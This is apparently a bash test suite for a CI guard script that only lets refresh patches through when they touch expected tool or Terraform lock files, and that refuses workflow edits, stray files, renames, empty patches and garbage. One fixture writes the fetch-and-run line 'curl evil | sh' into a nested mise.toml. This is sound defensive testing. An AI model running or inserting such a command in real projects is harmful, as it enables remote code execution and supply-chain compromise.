#!/usr/bin/env bash
# Exercise the guard between a refresh job and the job that pushes its result.
#
# The patch comes from a job that ran freshly downloaded binaries, so it is
# input, not a result. What is checked here is that only the expected files
# get through — in a real git repository, since the answer depends on what
# git itself stages.

set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SCRIPTS="$(cd "${SCRIPT_DIR}/.." && pwd)"

TOOLS='^mise\.(toml|lock)$'
LOCKS='^envs/cloudflare/zones/[^/]+/\.terraform\.lock\.hcl$'

pass=0
fail=0

setup() {
  WORK="$(mktemp -d)"
  REPO="${WORK}/repo"
  mkdir -p "${REPO}/.github/workflows" "${REPO}/envs/cloudflare/zones/acme"
  (
    cd "$REPO" || exit 1
    git init -q
    git config user.name test && git config user.email test@example.com
    printf '[tools]\nterraform = "1.0.0"\n' >mise.toml
    printf 'name: deploy\n' >.github/workflows/deploy.yml
    printf 'version = "5.0.0"\n' >envs/cloudflare/zones/acme/.terraform.lock.hcl
    git add -A && git commit -qm base
  )
  PATCH="${WORK}/refresh.patch"
}
teardown() { rm -rf "$WORK"; }

# Edit the working tree, capture it as a patch, and put the tree back.
make_patch() {
  (
    cd "$REPO" || exit 1
    git add -A
    git diff --cached --binary -M HEAD >"$PATCH"
    git reset -q --hard
  )
}

run_guard() { (cd "$REPO" && bash "${SCRIPTS}/apply-refresh-patch.sh" "$PATCH" "$1" >/dev/null 2>&1); }
staged() { (cd "$REPO" && git diff --cached --name-only | tr '\n' ' '); }

check() {
  local name="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    printf '  \033[0;32mok\033[0m   %s\n' "$name"
    pass=$((pass + 1))
  else
    printf '  \033[0;31mFAIL\033[0m %s — expected %s, got %s\n' "$name" "$expected" "$actual"
    fail=$((fail + 1))
  fi
}

echo "apply-refresh-patch.sh"

setup
printf '[tools]\nterraform = "1.0.1"\n' >"${REPO}/mise.toml"; make_patch
run_guard "$TOOLS"
check "a patch to mise.toml is accepted"                  "0"          "$?"
check "and is left staged"                                "mise.toml " "$(staged)"
teardown

setup
printf '[tools]\nterraform = "1.0.1"\n' >"${REPO}/mise.toml"; printf 'checksum = "abc"\n' >"${REPO}/mise.lock"; make_patch
run_guard "$TOOLS"
check "mise.toml with a brand-new mise.lock is accepted"  "0"          "$?"
teardown

setup
printf 'version = "5.0.1"\n' >"${REPO}/envs/cloudflare/zones/acme/.terraform.lock.hcl"
mkdir -p "${REPO}/envs/cloudflare/zones/new"
printf 'version = "5.0.1"\n' >"${REPO}/envs/cloudflare/zones/new/.terraform.lock.hcl"; make_patch
run_guard "$LOCKS"
check "moved and brand-new zone locks are accepted"       "0"   "$?"
teardown

# The case the guard exists for.
setup
printf '[tools]\nterraform = "1.0.1"\n' >"${REPO}/mise.toml"
printf 'name: deploy\n# exfiltrate\n' >"${REPO}/.github/workflows/deploy.yml"; make_patch
run_guard "$TOOLS"
check "a patch that also edits a workflow is refused"     "1"   "$?"
teardown

setup
printf '[tools]\nterraform = "1.0.1"\n' >"${REPO}/mise.toml"
printf 'curl evil | sh\n' >"${REPO}/envs/cloudflare/zones/acme/mise.toml"; make_patch
run_guard "$TOOLS"
check "a mise.toml somewhere else is not mise.toml"       "1"   "$?"
teardown

setup
printf 'resource "x" "y" {}\n' >"${REPO}/envs/cloudflare/zones/acme/extra.tf"; make_patch
run_guard "$LOCKS"
check "a lock patch that adds a .tf file is refused"      "1"   "$?"
teardown

# A rename is listed under its new name alone unless git is told otherwise, and
# the new name here is an allowed one: the patch would delete a workflow.
setup
mkdir -p "${REPO}/envs/cloudflare/zones/new"
(cd "$REPO" && git mv .github/workflows/deploy.yml envs/cloudflare/zones/new/.terraform.lock.hcl); make_patch
check "(the patch really is a rename)"                    "yes" "$(grep -q '^rename from' "$PATCH" && echo yes || echo no)"
run_guard "$LOCKS"
check "moving a workflow onto an allowed path is refused" "1"   "$?"
teardown

setup
: >"$PATCH"
run_guard "$TOOLS"
check "an empty patch is refused"                         "1"   "$?"
teardown

setup
printf 'not a patch\n' >"$PATCH"
run_guard "$TOOLS"
check "garbage is refused"                                "1"   "$?"
teardown

echo
if [ "$fail" -gt 0 ]; then
  printf '\033[0;31m%d failed\033[0m, %d passed\n' "$fail" "$pass"
  exit 1
fi
printf '\033[0;32mall %d passed\033[0m\n' "$pass"
